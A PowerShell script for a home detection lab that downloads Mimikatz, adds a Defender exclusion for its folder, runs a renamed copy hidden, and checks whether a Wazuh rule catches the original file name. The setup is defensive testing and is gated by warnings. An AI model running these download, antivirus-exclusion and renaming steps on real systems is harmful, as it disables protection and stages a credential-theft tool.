<#
.SYNOPSIS
  HOME / ISOLATED LAB ONLY - downloads Mimikatz and runs renamed copy to prove originalFileName detection.
.WARNING
  Never run on corporate / work endpoints. May trigger AV/EDR and violate policy.
#>
[CmdletBinding()]
param(
    [switch]$IUnderstandThisIsHomeOnly
)

$ErrorActionPreference = "Stop"
$Root = Split-Path -Parent (Split-Path -Parent $PSScriptRoot)

if (-not $IUnderstandThisIsHomeOnly) {
    Write-Host "[BLOCKED] This script is for HOME / ISOLATED lab use only." -ForegroundColor Red
    Write-Host "Re-run with:" -ForegroundColor Red
    Write-Host "  .\scripts\windows\04-lab-trigger-mimikatz.ps1 -IUnderstandThisIsHomeOnly" -ForegroundColor Red
    Write-Host "On the work PC use instead:" -ForegroundColor Red
    Write-Host "  .\scripts\windows\03-lab-trigger-safe.ps1" -ForegroundColor Red
    exit 1
}

Write-Host "[WARN] Mimikatz path enabled. Ensure this is NOT a corporate endpoint." -ForegroundColor Yellow

$outDir = Join-Path $Root "lab-artifacts\mimikatz-home"
New-Item -ItemType Directory -Force -Path $outDir | Out-Null

try {
    Add-MpPreference -ExclusionPath $outDir -ErrorAction Stop
    Write-Host "[OK] Defender exclusion added for $outDir" -ForegroundColor Green
} catch {
    Write-Host "[WARN] Could not set Defender exclusion: $($_.Exception.Message)" -ForegroundColor Yellow
}

$zip = Join-Path $outDir "mimikatz.zip"
$url = "https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip"
if (-not (Test-Path $zip)) {
    Write-Host "[..] Downloading Mimikatz trunk zip..." -ForegroundColor Cyan
    Invoke-WebRequest -Uri $url -OutFile $zip -UseBasicParsing
    Unblock-File -Path $zip
}

Expand-Archive -Path $zip -DestinationPath $outDir -Force
$src = Get-ChildItem -Path $outDir -Recurse -Filter "mimikatz.exe" | Select-Object -First 1
if (-not $src) {
    Write-Host "[ERROR] mimikatz.exe not found after extract." -ForegroundColor Red
    exit 1
}

$renamed = Join-Path $outDir "mimisafe.exe"
Copy-Item $src.FullName $renamed -Force
Write-Host "[..] Launching renamed binary (originalFileName still mimikatz.exe): $renamed" -ForegroundColor Cyan
Start-Process -FilePath $renamed -ArgumentList @("--") -WindowStyle Hidden -ErrorAction SilentlyContinue
Start-Sleep -Seconds 2
Get-Process -Name "mimisafe" -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue

Write-Host "[OK] Trigger attempted. Check Wazuh for rule 100002." -ForegroundColor Green
